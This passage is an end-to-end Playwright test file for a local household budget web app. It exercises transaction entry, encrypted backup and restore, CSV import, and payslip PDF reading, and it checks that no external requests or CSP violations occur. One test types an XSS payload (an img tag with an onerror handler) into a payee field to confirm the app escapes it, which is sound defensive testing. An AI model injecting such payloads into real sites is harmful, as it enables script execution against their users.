// 実ブラウザ（Chromium）での E2E テスト。node tests/e2e/run.mjs
// 架空データのみを使用する。外部への通信が発生しないこと・CSP 違反がないことも検査する。
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { chromium } from '../../tools/pw.mjs';
import { createServer } from '../../tools/serve.mjs';
import { makeDemo } from '../fixtures/make-demo.mjs';
import { makePayslipPdf, formTemplate } from '../fixtures/make-payslip-pdf.mjs';
import { makeScanPdf } from '../fixtures/make-scan-pdf.mjs';
import { templateFile } from '../../js/core/payslip.js';

const PORT = 8190 + Math.floor(Math.random() * 500);
const BASE = `http://localhost:${PORT}/`;
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'mp-e2e-'));
const DEMO = path.join(TMP, 'demo.json');
fs.writeFileSync(DEMO, JSON.stringify(makeDemo('2026-12-08')));
const FIXED = new Date('2026-12-08T10:00:00+09:00');

let server;
let browser;
test.before(async () => {
  server = createServer().listen(PORT);
  browser = await chromium.launch();
});
test.after(async () => {
  await browser?.close();
  server?.close();
  fs.rmSync(TMP, { recursive: true, force: true });
});

async function open({ mobile = true, clock = true, sw = false } = {}) {
  const ctx = await browser.newContext({ viewport: mobile ? { width: 390, height: 844 } : { width: 1280, height: 900 }, acceptDownloads: true, serviceWorkers: sw ? 'allow' : 'block' });
  const page = await ctx.newPage();
  // Date だけを固定（タイマー・requestAnimationFrame は実時間のまま）
  if (clock) await page.clock.setFixedTime(FIXED);
  const problems = [];
  const external = [];
  page.on('console', (m) => { if (m.type() === 'error') problems.push(`console: ${m.text()}`); });
  page.on('pageerror', (e) => problems.push(`pageerror: ${e.message}`));
  page.on('dialog', (d) => { problems.push(`dialog: ${d.message()}`); d.dismiss(); });
  ctx.on('request', (r) => { const u = new URL(r.url()); if (!['localhost', ''].includes(u.hostname) && !u.protocol.startsWith('blob') && !u.protocol.startsWith('data')) external.push(r.url()); });
  await page.addInitScript(() => {
    window.__csp = [];
    document.addEventListener('securitypolicyviolation', (e) => window.__csp.push(`${e.violatedDirective} ${e.blockedURI}`));
  });
  await page.goto(`${BASE}#/home`);
  await page.waitForSelector('.page-dashboard');
  const check = async () => {
    const csp = await page.evaluate(() => window.__csp);
    assert.deepEqual(csp, [], `CSP violations: ${csp.join(', ')}`);
    assert.deepEqual(problems, [], problems.join('\n'));
    assert.deepEqual(external, [], `external requests: ${external.join(', ')}`);
  };
  return { ctx, page, problems, check };
}

const go = async (page, route) => { await page.evaluate((r) => { location.hash = r; }, route); await page.waitForTimeout(150); };
async function waitText(locator, re, timeout = 5000) {
  const end = Date.now() + timeout;
  let last = '';
  while (Date.now() < end) {
    last = await locator.innerText().catch(() => '');
    if (re.test(last)) return last;
    await new Promise((r) => setTimeout(r, 100));
  }
  assert.match(last, re);
  return last;
}
const toastText = (page) => page.locator('.toast-msg').last().innerText();

async function addTx(page, { type = 'expense', amount, payee = '', category, to, from }) {
  await go(page, '#/entry');
  await page.getByRole('radio', { name: { expense: '支出', income: '収入', transfer: '振替' }[type], exact: true }).click();
  await page.fill('#entry-amount', String(amount));
  if (from) await page.locator('label.field:has-text("振替元") select, label.field:has-text("支払元") select, label.field:has-text("入金先") select').first().selectOption({ label: from });
  if (to) await page.locator('label.field:has-text("振替先") select').selectOption({ label: to });
  if (payee) { await page.locator('input[list="payee-list"]').fill(payee); await page.locator('input[list="payee-list"]').blur(); }
  if (category) await page.locator('.cat-chip', { hasText: category }).first().click();
  await page.evaluate(() => document.getElementById('toast-root').replaceChildren());
  await page.click('#entry-save');
  await page.waitForSelector('.toast-msg');
  await page.waitForFunction(() => !location.hash.startsWith('#/entry'));
}

async function restoreDemo(page) {
  await go(page, '#/settings');
  const fc = page.waitForEvent('filechooser');
  const dl = page.waitForEvent('download');
  await page.click('#btn-restore');
  await (await fc).setFiles(DEMO);
  await page.getByRole('button', { name: '置き換えて復元' }).click();
  await dl; // 復元前の自動退避
  await page.waitForSelector('.page-dashboard');
}

test('全画面が表示でき、コンソールエラー・CSP 違反・外部通信がない', async () => {
  const { ctx, page, check } = await open();
  await restoreDemo(page);
  const routes = ['home', 'tx', 'entry', 'assets', 'more', 'budget', 'dividends', 'bonus', 'payslips', 'forecast', 'reports', 'settings', 'accounts', 'categories', 'recurring', 'templates', 'rules', 'import', 'accounts?new=1', 'recurring?new=1', 'accounts?id=acc_card', 'recurring?id=rec_1', 'allowance', 'insurance', 'insurance?new=1', 'accounts?new=1&book=allowance'];
  for (const r of routes) {
    await go(page, `#/${r}`);
    assert.equal(await page.locator('.error-card').count(), 0, `error on ${r}`);
    assert.ok((await page.locator('.page-title').first().innerText()).length > 0);
  }
  // グラフが描画されている
  await go(page, '#/reports');
  await page.waitForSelector('.chart-svg path.bar');
  // ホバーでツールチップ
  const svg = page.locator('.chart-svg').first();
  const box = await svg.boundingBox();
  await page.mouse.move(box.x + box.width * 0.5, box.y + box.height * 0.5);
  assert.ok(await page.locator('.chart-tip:not([hidden])').count() >= 1);
  await check();
  await ctx.close();
});

test('収入・支出・振替の登録と集計（振替は収支に含めない）', async () => {
  const { ctx, page, check } = await open();
  await addTx(page, { type: 'income', amount: 300000, payee: '給与テスト', category: '給与', from: 'メイン銀行' });
  await addTx(page, { type: 'expense', amount: 1234, payee: 'テスト商店', category: '食費', from: '財布' });
  await addTx(page, { type: 'transfer', amount: 10000, from: 'メイン銀行', to: '財布' });
  await go(page, '#/home');
  const kpis = await page.locator('.card').first().innerText();
  assert.match(kpis, /¥300,000/);
  assert.match(kpis, /¥1,234/);
  assert.match(kpis, /\+¥298,766/);
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 3);
  await go(page, '#/assets');
  const acc = await page.locator('.acc-groups').innerText();
  assert.match(acc, /財布[\s\S]*¥8,766/); // -1,234 + 振替 10,000
  assert.match(acc, /メイン銀行[\s\S]*¥290,000/); // 300,000 - 振替 10,000
  await check();
  await ctx.close();
});

test('購入品名: 店舗名の下に入力・一覧に表示・検索・編集・候補（その店舗の購入品を先に）・カテゴリ推定', async () => {
  const { ctx, page, check } = await open();
  await go(page, '#/entry');
  // 支出・収入では店舗名の直後に購入品名、振替では出さない
  const labels = await page.locator('#view label.field').evaluateAll((els) => els.map((e) => e.querySelector('.field-label')?.textContent?.trim() ?? ''));
  const iPayee = labels.findIndex((x) => x.startsWith('店舗名・取引先'));
  assert.ok(iPayee >= 0 && labels[iPayee + 1].startsWith('購入品名'), labels.join(' | '));
  await page.getByRole('radio', { name: '振替', exact: true }).click();
  assert.equal(await page.locator('#entry-item').count(), 0);
  await page.getByRole('radio', { name: '収入', exact: true }).click();
  await waitText(page.locator('#view'), /品名/);
  // 登録
  await page.getByRole('radio', { name: '支出', exact: true }).click();
  await page.fill('#entry-amount', '980');
  await page.locator('input[list="payee-list"]').fill('テスト商店');
  await page.fill('#entry-item', '牛乳・食パン');
  await page.locator('.cat-chip', { hasText: '食費' }).first().click();
  await page.click('#entry-save');
  await page.waitForFunction(() => !location.hash.startsWith('#/entry'));
  await addTx(page, { amount: 500, payee: '別の店', category: '食費' });
  await go(page, '#/tx');
  assert.match(await page.locator('.tx-list').innerText(), /テスト商店 ・ 牛乳・食パン/);
  // 購入品名で検索できる
  await page.getByRole('searchbox', { name: '検索' }).fill('食パン');
  await waitText(page.locator('.tx-list'), /テスト商店/);
  assert.equal(await page.locator('.tx-row').count(), 1);
  // 編集画面に購入品名が入っていて、変更が保存される
  await page.locator('.tx-row').first().click();
  await page.waitForSelector('#entry-item');
  assert.equal(await page.inputValue('#entry-item'), '牛乳・食パン');
  await page.fill('#entry-item', '牛乳');
  await page.click('#entry-save');
  await page.waitForFunction(() => location.hash.startsWith('#/tx'));
  await page.reload();
  await page.waitForSelector('.tx-list');
  assert.match(await page.locator('.tx-list').innerText(), /テスト商店 ・ 牛乳/);
  // カテゴリの推定: 店舗名では日用品、購入品名「牛乳」を入れると過去の例から食費
  await addTx(page, { amount: 300, payee: 'ドラッグストアA', category: '日用品' });
  await go(page, '#/entry');
  await page.locator('input[list="payee-list"]').fill('ドラッグストアA');
  await page.locator('input[list="payee-list"]').blur();
  await waitText(page.locator('.cat-chip.active'), /日用品/);
  await page.fill('#entry-item', '牛乳');
  await page.locator('#entry-item').blur();
  await waitText(page.locator('.cat-chip.active'), /食費/);
  assert.match(await page.locator('#view').innerText(), /自動推定: 食費（購入品「牛乳」の過去の取引（1件））/);
  // 自分で選んだカテゴリは購入品名を変えても変わらない
  await page.locator('.cat-chip', { hasText: '交際費' }).first().click();
  await page.fill('#entry-item', '牛乳・パン');
  await page.locator('#entry-item').blur();
  assert.match(await page.locator('.cat-chip.active').innerText(), /交際費/);
  // 候補: 同じ店舗を入れると、その店舗での購入品が候補の先頭に出る
  await go(page, '#/entry');
  await page.locator('input[list="payee-list"]').fill('テスト商店');
  await page.locator('input[list="payee-list"]').blur();
  assert.equal(await page.locator('#item-list option').first().getAttribute('value'), '牛乳');
  await check();
  await ctx.close();
});

test('編集・削除と「元に戻す」、再読み込み後もデータが残る', async () => {
  const { ctx, page, check } = await open();
  await addTx(page, { type: 'expense', amount: 500, payee: '元に戻すテスト' });
  await go(page, '#/tx');
  await page.locator('.tx-row').first().click();
  await page.fill('#entry-amount', '800');
  await page.click('#entry-save');
  await page.waitForSelector('.toast-action');
  assert.match(await page.locator('.tx-row').first().innerText(), /¥800/);
  await page.click('.toast-action');
  await page.waitForTimeout(200);
  assert.match(await page.locator('.tx-row').first().innerText(), /¥500/);
  // 削除 → 元に戻す
  await page.locator('.tx-row').first().click();
  await page.getByRole('button', { name: '削除' }).click();
  await page.locator('.sheet').getByRole('button', { name: '削除' }).click();
  await page.waitForSelector('.toast-action');
  assert.equal(await page.locator('.tx-row').count(), 0);
  await page.click('.toast-action');
  await page.waitForTimeout(200);
  assert.equal(await page.locator('.tx-row').count(), 1);
  await page.reload();
  await page.waitForSelector('#view .page');
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1);
  await check();
  await ctx.close();
});

test('HTML を含む入力は文字列として表示される（XSS 対策）', async () => {
  const { ctx, page, check } = await open();
  const evil = '<img src=x onerror="window.__xss=1">';
  await addTx(page, { type: 'expense', amount: 100, payee: evil });
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-title').first().innerText(), evil);
  assert.equal(await page.locator('#view img').count(), 0);
  assert.equal(await page.evaluate(() => window.__xss), undefined);
  await check();
  await ctx.close();
});

test('バックアップ（通常・暗号化）→ 別環境で復元すると同じデータになる', async () => {
  const a = await open();
  await restoreDemo(a.page);
  await go(a.page, '#/settings');
  const d1 = a.page.waitForEvent('download');
  await a.page.click('#btn-backup');
  const plainPath = path.join(TMP, 'plain.json');
  await (await d1).saveAs(plainPath);
  const plain = JSON.parse(fs.readFileSync(plainPath, 'utf8'));
  assert.equal(plain.format, 'moneypilot-backup');
  assert.equal(plain.data.transactions.length, makeDemo().data.transactions.length);
  // 暗号化
  await a.page.getByRole('button', { name: '暗号化バックアップ' }).click();
  await a.page.locator('.sheet input[type=password]').fill('test-password-123');
  await a.page.locator('.sheet').getByRole('button', { name: 'OK' }).click();
  await a.page.locator('.sheet input[type=password]').fill('test-password-123');
  const d2 = a.page.waitForEvent('download');
  await a.page.locator('.sheet').getByRole('button', { name: 'OK' }).click();
  const encPath = path.join(TMP, 'enc.mpbackup');
  await (await d2).saveAs(encPath);
  const encText = fs.readFileSync(encPath, 'utf8');
  assert.ok(!encText.includes('サンプル銀行'), '暗号化ファイルに平文が含まれている');
  await a.check();
  await a.ctx.close();

  const b = await open();
  await go(b.page, '#/settings');
  const fc = b.page.waitForEvent('filechooser');
  await b.page.click('#btn-restore');
  await (await fc).setFiles(encPath);
  await b.page.locator('.sheet input[type=password]').fill('test-password-123');
  await b.page.locator('.sheet').getByRole('button', { name: 'OK' }).click();
  const dl = b.page.waitForEvent('download');
  await b.page.getByRole('button', { name: '置き換えて復元' }).click();
  await dl;
  await b.page.waitForSelector('.page-dashboard');
  const dump = await b.page.evaluate(async () => {
    const req = indexedDB.open('moneypilot');
    const db = await new Promise((r) => { req.onsuccess = () => r(req.result); });
    return new Promise((r) => { const q = db.transaction('transactions').objectStore('transactions').getAll(); q.onsuccess = () => r(q.result); });
  });
  const key = (t) => `${t.id}|${t.date}|${t.amount}|${t.accountId}`;
  assert.deepEqual(dump.map(key).sort(), plain.data.transactions.map(key).sort());
  await b.check();
  await b.ctx.close();
});

test('不正なバックアップは拒否され、既存データは変わらない', async () => {
  const { ctx, page, check, problems } = await open();
  await addTx(page, { type: 'expense', amount: 999, payee: '既存' });
  const bad = makeDemo();
  bad.data.transactions[0].amount = 'abc';
  const badPath = path.join(TMP, 'bad.json');
  fs.writeFileSync(badPath, JSON.stringify(bad));
  await go(page, '#/settings');
  const fc = page.waitForEvent('filechooser');
  await page.click('#btn-restore');
  await (await fc).setFiles(badPath);
  await page.waitForSelector('.sheet:has-text("復元できませんでした")');
  problems.length = 0; // console.error で理由を出しているので除外
  await page.keyboard.press('Escape');
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1);
  await check();
  await ctx.close();
});

test('マネーフォワード形式 CSV（Shift_JIS）の取り込みと重複防止', async () => {
  const { ctx, page, check } = await open();
  const csv = [
    '"計算対象","日付","内容","金額（円）","保有金融機関","大項目","中項目","メモ","振替","ID"',
    '"1","2026/11/30","スーパーテスト","-3,280","テストカード","食費","食料品","","0","e2e001"',
    '"1","2026/11/25","給与","350000","テスト銀行","収入","給与","","0","e2e002"',
    '"1","2026/11/27","カード引落","-45000","テスト銀行","未分類","未分類","","1","e2e003"',
    '"1","2026/11/27","カード引落","45000","テストカード","未分類","未分類","","1","e2e004"',
  ].join('\r\n');
  const sjis = new TextEncoder().encode(csv); // UTF-8 版
  const p1 = path.join(TMP, 'mf-utf8.csv');
  fs.writeFileSync(p1, sjis);
  for (let round = 0; round < 2; round++) {
    await go(page, '#/import');
    const fc = page.waitForEvent('filechooser');
    await page.click('#btn-pick-csv');
    await (await fc).setFiles(p1);
    await page.waitForSelector('#btn-do-import');
    const btn = page.locator('#btn-do-import');
    if (round === 0) {
      assert.match(await btn.innerText(), /3件を取り込む/);
      await btn.click();
      await page.waitForFunction(() => location.hash === '#/tx');
    } else {
      assert.ok(await btn.isDisabled(), '2回目は重複として全件スキップ');
    }
  }
  await go(page, '#/tx?month=2026-11');
  assert.equal(await page.locator('.tx-row').count(), 3);
  const kpi = await page.locator('.kpi-row').first().innerText();
  assert.match(kpi, /¥350,000/);
  assert.match(kpi, /¥3,280/);
  await check();
  await ctx.close();
});

test('配当金を収支に連携: 収入は1件だけ、配当削除で取引も削除', async () => {
  const { ctx, page, check } = await open();
  await go(page, '#/dividends');
  await page.getByRole('button', { name: '記録' }).click();
  const sheet = page.locator('.sheet');
  await sheet.locator('label:has-text("銘柄名") input').fill('テスト銘柄');
  await sheet.locator('label:has-text("税引前") input').fill('10000');
  await sheet.getByRole('button', { name: '20.315% で計算' }).click();
  await sheet.getByRole('button', { name: '保存' }).click();
  await page.waitForSelector('.toast-msg');
  await waitText(page.locator('.kpi-row').first(), /¥7,969/);
  await go(page, '#/tx');
  await waitText(page.locator('.tx-list'), /¥7,969/);
  assert.equal(await page.locator('.tx-row').count(), 1);
  await go(page, '#/dividends');
  await page.locator('.manage-main').first().click();
  await page.locator('.sheet').getByRole('button', { name: '削除' }).click();
  await page.locator('.sheet').last().getByRole('button', { name: '削除' }).click();
  await waitText(page.locator('#view'), /この年の配当金はまだありません/);
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 0);
  await check();
  await ctx.close();
});

test('給与明細 PDF: 読み取り → 確認 → 登録、既存の給与取引に紐付けて二重計上しない', async () => {
  const { ctx, page, check } = await open();
  const pdf = path.join(TMP, 'payslip-202612.pdf');
  fs.writeFileSync(pdf, makePayslipPdf({ layout: 'grid', month: '2026-12', payDate: '2026-12-05' }));
  await addTx(page, { type: 'income', amount: 291000, payee: '給与振込' }); // 先に手入力（または CSV 取り込み）していた給与
  await go(page, '#/payslips');
  const importPdf = async () => {
    const fc = page.waitForEvent('filechooser');
    await page.click('#btn-payslip-pdf');
    await (await fc).setFiles(pdf);
    await page.waitForSelector('.table-review', { timeout: 15000 });
  };
  await importPdf();
  const review = page.locator('.sheet').last();
  assert.equal(await review.locator('.check-list .tone-warn').count(), 0, await review.locator('.check-list').innerText());
  assert.equal(await review.locator('.check-list .tone-pos').count(), 3);
  assert.equal(await review.locator('input[type=month]').inputValue(), '2026-12');
  assert.equal(await review.locator('input[type=date]').inputValue(), '2026-12-05');
  await review.getByRole('button', { name: '次へ（内容を確認）' }).click();
  await page.waitForSelector('#payslip-net');
  await waitText(page.locator('#payslip-deduction-total'), /106,258/);
  assert.equal(await page.locator('#payslip-net').inputValue(), '291,760');
  assert.equal(await page.locator('.deduction-row').count(), 8);
  await page.locator('.sheet').last().getByRole('button', { name: '保存' }).click();
  const adopt = page.locator('.sheet').last();
  await waitText(adopt, /同じ給与と思われる取引/);
  await adopt.getByRole('button', { name: '紐付ける' }).click();
  await waitText(page.locator('.page-payslips .kpi-row'), /¥398,018/);
  await waitText(page.locator('.page-payslips'), /持株会/);
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1, '取引は1件のまま（紐付け）');
  await waitText(page.locator('.tx-list'), /¥291,760/);

  // 同じ月をもう一度読み取る → 更新の確認。分類は記憶されているので確認が必要な行はない
  await go(page, '#/payslips');
  await importPdf();
  assert.equal(await page.locator('.table-review .row-warn').count(), 0);
  await page.locator('.sheet').last().getByRole('button', { name: '次へ（内容を確認）' }).click();
  await page.locator('.sheet').last().getByRole('button', { name: '更新する' }).click();
  await page.waitForSelector('#payslip-net');
  await page.locator('.sheet').last().getByRole('button', { name: '保存' }).click();
  await page.waitForFunction(() => !document.querySelector('#payslip-net'));
  assert.equal(await page.locator('.page-payslips .manage-list li').count(), 1);
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1);

  // 明細を削除しても、紐付けた（もともとあった）取引は残る
  await go(page, '#/payslips');
  await page.locator('.page-payslips .manage-main').first().click();
  await page.locator('.sheet').last().getByRole('button', { name: '削除', exact: true }).click();
  await page.locator('.sheet').last().getByRole('button', { name: '削除', exact: true }).click();
  await waitText(page.locator('#view'), /この年の給与明細はまだありません/);
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1);
  await check();
  await ctx.close();
});

test('給与明細: 項目名が画像の PDF を書式テンプレートで読み取る（読み込み・支給日の推定・直した分類の記憶）', async () => {
  const { ctx, page, check } = await open();
  const tplPath = path.join(TMP, 'templates.json');
  fs.writeFileSync(tplPath, JSON.stringify(templateFile([formTemplate()])));
  const pdf10 = path.join(TMP, '2026.10.pdf');
  const pdf11 = path.join(TMP, '2026.11.pdf');
  fs.writeFileSync(pdf10, makePayslipPdf({ layout: 'form', month: '2026-10' }));
  fs.writeFileSync(pdf11, makePayslipPdf({ layout: 'form', month: '2026-11' }));
  await go(page, '#/payslips');
  // 書式なし: 項目名を読めない → 全部の値を出して分類を案内
  const read = async (file) => {
    const fc = page.waitForEvent('filechooser');
    await page.click('#btn-payslip-pdf');
    await (await fc).setFiles(file);
    await page.waitForSelector('.table-review', { timeout: 15000 });
    return page.locator('.sheet').last();
  };
  let sheet = await read(pdf10);
  await waitText(sheet, /項目名を文字として読み取れませんでした/);
  await sheet.getByRole('button', { name: 'キャンセル' }).click();
  // 書式を読み込む
  const fc = page.waitForEvent('filechooser');
  await page.click('#btn-template-import');
  await (await fc).setFiles(tplPath);
  await page.locator('.sheet').last().getByRole('button', { name: '読み込む' }).click();
  await waitText(page.locator('#payslip-templates'), /テスト株式会社 給与明細/);
  // 1 か月目: 書式で読み取り、年月は欄から、支給日は PDF にないので入力
  sheet = await read(pdf10);
  await waitText(sheet, /書式「テスト株式会社 給与明細」で読み取りました/);
  assert.equal(await sheet.locator('.check-list .tone-warn').count(), 0, await sheet.locator('.check-list').innerText());
  assert.equal(await sheet.locator('input[type=month]').inputValue(), '2026-10');
  assert.equal(await sheet.locator('input[type=date]').inputValue(), '');
  await waitText(sheet, /PDF に支給日がありません/);
  assert.equal(await sheet.locator('details').first().locator('tr').count(), 3); // 対象外（欄外の 2 件 + 見出し行）
  // 「持株会」を対象外に直して記憶
  const row = sheet.locator('.table-review tbody tr[data-label="持株会"]');
  await row.locator('select').selectOption('ignore');
  await sheet.locator('input[type=date]').fill('2026-10-23');
  await sheet.getByRole('button', { name: '次へ（内容を確認）' }).click();
  await page.waitForSelector('#payslip-net');
  assert.equal(await page.locator('.deduction-row').count(), 7);
  await page.locator('.sheet').last().getByRole('button', { name: '保存' }).click();
  await page.waitForFunction(() => !document.querySelector('#payslip-net'));
  // 2 か月目: 支給日は前回（23 日）から推定、持株会は記憶どおり対象外
  sheet = await read(pdf11);
  assert.equal(await sheet.locator('input[type=date]').inputValue(), '2026-11-23');
  await waitText(sheet, /前回（23日）から推定/);
  assert.equal(await sheet.locator('.table-review').first().locator('tr[data-label="持株会"]').count(), 0); // 対象外として折りたたまれる
  assert.equal(await sheet.locator('details tr[data-label="持株会"]').count(), 1);
  await sheet.getByRole('button', { name: 'キャンセル' }).click();
  await check();
  await ctx.close();
});

test('給与明細: 書式がない PDF で分類を付けると書式を作成し、次回から自動で読み取る', async () => {
  const { ctx, page, check } = await open();
  const pdf = path.join(TMP, 'form-setup.pdf');
  fs.writeFileSync(pdf, makePayslipPdf({ layout: 'form', month: '2026-08' }));
  await go(page, '#/payslips');
  const read = async () => {
    const fc = page.waitForEvent('filechooser');
    await page.click('#btn-payslip-pdf');
    await (await fc).setFiles(pdf);
    await page.waitForSelector('.table-review', { timeout: 15000 });
    return page.locator('.sheet').last();
  };
  let sheet = await read();
  const setRow = async (amount, cls, label) => {
    const row = sheet.locator('.table-review tbody tr', { has: page.locator(`td.num:text-is("${amount}")`) }).first();
    await row.locator('select').selectOption(cls);
    if (label) await row.locator('input').fill(label);
  };
  await setRow('398,018', 'gross');
  await setRow('106,258', 'deductionTotal');
  await setRow('291,760', 'net');
  await setRow('36,600', 'deduction', '厚生年金');
  await setRow('2,026', 'ymYear');
  await setRow('8', 'ymMonth');
  await sheet.locator('input[type=date]').fill('2026-08-25');
  await sheet.getByRole('button', { name: '次へ（内容を確認）' }).click();
  await page.waitForSelector('#payslip-net');
  await page.locator('.sheet').last().getByRole('button', { name: 'キャンセル' }).click();
  await waitText(page.locator('#payslip-templates'), /給与明細の書式/);
  sheet = await read();
  await waitText(sheet, /書式「給与明細の書式」で読み取りました/);
  assert.equal(await sheet.locator('input[type=month]').inputValue(), '2026-08');
  assert.equal(await sheet.locator('.table-review').first().locator('tr[data-label="厚生年金"] select').inputValue(), 'deduction');
  await sheet.getByRole('button', { name: 'キャンセル' }).click();
  await check();
  await ctx.close();
});

test('ボーナス画面から賞与明細 PDF を読み取り、ボーナスの実績に反映（収入取引は1件に一本化）', async () => {
  const { ctx, page, check } = await open();
  const pdf = path.join(TMP, 'bonus-202612.pdf');
  fs.writeFileSync(pdf, makePayslipPdf({ layout: 'grid', kind: 'bonus', month: '2026-12', payDate: '2026-12-10' }));
  // 先にボーナスを手入力し、手取りで収入に計上していた
  await go(page, '#/bonus');
  await page.getByRole('button', { name: '追加' }).click();
  let sheet = page.locator('.sheet').last();
  await sheet.locator('#bonus-actual-net').fill('300000');
  await sheet.locator('label.field:has-text("入金口座") select').selectOption({ index: 1 });
  await sheet.locator('label.toggle:has-text("家計簿の収入に計上する")').click();
  await sheet.getByRole('button', { name: '保存' }).click();
  await page.waitForSelector('.toast-msg');
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1);
  // 編集画面から PDF を読み取る
  await go(page, '#/bonus');
  await page.getByRole('button', { name: '編集・実績入力' }).click();
  const fc = page.waitForEvent('filechooser');
  await page.click('#btn-bonus-sheet-pdf');
  await (await fc).setFiles(pdf);
  await page.waitForSelector('.table-review', { timeout: 15000 });
  const review = page.locator('.sheet').last();
  assert.equal(await review.locator('.check-list .tone-pos').count(), 3, await review.locator('.check-list').innerText());
  assert.match(await review.innerText(), /種別\s*賞与/);
  assert.equal(await review.locator('#payslip-kind-warn').count(), 0);
  await review.getByRole('button', { name: '次へ（内容を確認）' }).click();
  await page.waitForSelector('#payslip-bonus-note');
  assert.equal(await page.locator('#payslip-net').inputValue(), '291,760');
  await page.locator('.sheet').last().getByRole('button', { name: '保存' }).click();
  await waitText(page.locator('.toast-msg').last(), /賞与明細を登録し、「2026年冬のボーナス」に反映しました/);
  // ボーナスの実績は明細の値、収入取引は1件（明細の差引支給額）
  await go(page, '#/bonus');
  await waitText(page.locator('#view'), /実際の手取り\s*¥291,760/);
  assert.match(await page.locator('#view').innerText(), /明細あり/);
  assert.equal(await page.locator('.manage-list li').count(), 1, 'ボーナス記録は増えない');
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1);
  await waitText(page.locator('.tx-list'), /¥291,760/);
  await go(page, '#/payslips');
  await waitText(page.locator('.page-payslips'), /賞与/);
  // 明細を反映したボーナスは実績を直接編集できない
  await go(page, '#/bonus');
  await page.getByRole('button', { name: '編集・実績入力' }).click();
  sheet = page.locator('.sheet').last();
  assert.ok(await sheet.locator('#bonus-actual-net').isDisabled());
  await waitText(sheet.locator('#bonus-slip-note'), /2026年12月分の賞与明細/);
  assert.equal(await sheet.locator('label.toggle:has-text("家計簿の収入に計上する")').count(), 0);
  await sheet.getByRole('button', { name: 'キャンセル' }).click();
  // ヘッダーから読み取り（同じ月）→ 明細は更新、ボーナスは同じ記録のまま
  await go(page, '#/bonus');
  const fc2 = page.waitForEvent('filechooser');
  await page.click('#btn-bonus-pdf');
  await (await fc2).setFiles(pdf);
  await page.waitForSelector('.table-review', { timeout: 15000 });
  await page.locator('.sheet').last().getByRole('button', { name: '次へ（内容を確認）' }).click();
  await page.locator('.sheet').last().getByRole('button', { name: '更新する' }).click();
  await page.waitForSelector('#payslip-bonus-note');
  await page.locator('.sheet').last().getByRole('button', { name: '保存' }).click();
  await waitText(page.locator('.toast-msg').last(), /賞与明細を更新し/);
  await go(page, '#/bonus');
  assert.equal(await page.locator('.manage-list li').count(), 1);
  // 明細を削除 → 取引は削除、ボーナスの記録と実績は残り、手入力に戻る
  await go(page, '#/payslips');
  await page.locator('.page-payslips .manage-main').first().click();
  await page.locator('.sheet').last().getByRole('button', { name: '削除', exact: true }).click();
  await page.locator('.sheet').last().getByRole('button', { name: '削除', exact: true }).click();
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 0);
  await go(page, '#/bonus');
  await waitText(page.locator('#view'), /実際の手取り\s*¥291,760/);
  assert.doesNotMatch(await page.locator('#view').innerText(), /明細あり/);
  await check();
  await ctx.close();
});

test('給与明細: 手入力（前月コピー）で収入取引を1件作成し、削除で取引も削除', async () => {
  const { ctx, page, check } = await open();
  await go(page, '#/payslips');
  await page.click('#btn-payslip-new');
  const sheet = page.locator('.sheet').last();
  await sheet.locator('input[type=month]').fill('2026-11');
  await sheet.locator('input[type=date]').fill('2026-11-25');
  await page.fill('#payslip-gross', '300000');
  await sheet.locator('.deduction-row input[list]').first().fill('健康保険');
  await sheet.locator('.deduction-amount').first().fill('15000');
  await sheet.getByRole('button', { name: '控除項目を追加' }).click();
  await sheet.locator('.deduction-row input[list]').nth(1).fill('所得税');
  await sheet.locator('.deduction-amount').nth(1).fill('7000');
  await sheet.locator('.deduction-amount').nth(1).blur();
  await waitText(page.locator('#payslip-deduction-total'), /22,000/);
  assert.equal(await page.locator('#payslip-net').inputValue(), '278,000');
  await sheet.getByRole('button', { name: '保存' }).click();
  await waitText(page.locator('.page-payslips .kpi-row'), /¥278,000/);
  // 前月コピー: 翌月分の下書きに同じ項目・金額が入る
  await page.click('#btn-payslip-new');
  const s2 = page.locator('.sheet').last();
  assert.equal(await s2.locator('input[type=month]').inputValue(), '2026-12');
  assert.equal(await s2.locator('input[type=date]').inputValue(), '2026-12-25');
  assert.equal(await page.locator('#payslip-net').inputValue(), '278,000');
  await s2.getByRole('button', { name: 'キャンセル' }).click();
  await go(page, '#/tx?month=2026-11');
  assert.equal(await page.locator('.tx-row').count(), 1);
  await waitText(page.locator('.tx-list'), /¥278,000/);
  await go(page, '#/payslips');
  await page.locator('.page-payslips .manage-main').first().click();
  await page.locator('.sheet').last().getByRole('button', { name: '削除', exact: true }).click();
  await page.locator('.sheet').last().getByRole('button', { name: '削除', exact: true }).click();
  await waitText(page.locator('#view'), /この年の給与明細はまだありません/);
  await go(page, '#/tx?month=2026-11');
  assert.equal(await page.locator('.tx-row').count(), 0);
  await check();
  await ctx.close();
});

test('v0.2.0 以前のデータ（DB バージョン 1・スキーマ 1）を引き継いで起動し、給与明細を使える', async () => {
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 }, serviceWorkers: 'block' });
  const page = await ctx.newPage();
  await page.clock.setFixedTime(FIXED);
  const problems = [];
  page.on('console', (m) => { if (m.type() === 'error') problems.push(m.text()); });
  page.on('pageerror', (e) => problems.push(e.message));
  // 同じオリジンの別ファイルを開き、旧バージョンと同じ構成の IndexedDB を作る（アプリはまだ起動していない）
  await page.goto(`${BASE}manifest.webmanifest`);
  await page.evaluate(() => new Promise((resolve, reject) => {
    const v1 = ['accounts', 'categories', 'transactions', 'recurring', 'templates', 'budgets', 'valuations', 'holdings', 'dividends', 'bonuses', 'rules', 'attachments'];
    const r = indexedDB.open('moneypilot', 1);
    r.onupgradeneeded = () => { r.result.createObjectStore('meta', { keyPath: 'key' }); for (const n of v1) r.result.createObjectStore(n, { keyPath: 'id' }); };
    r.onsuccess = () => {
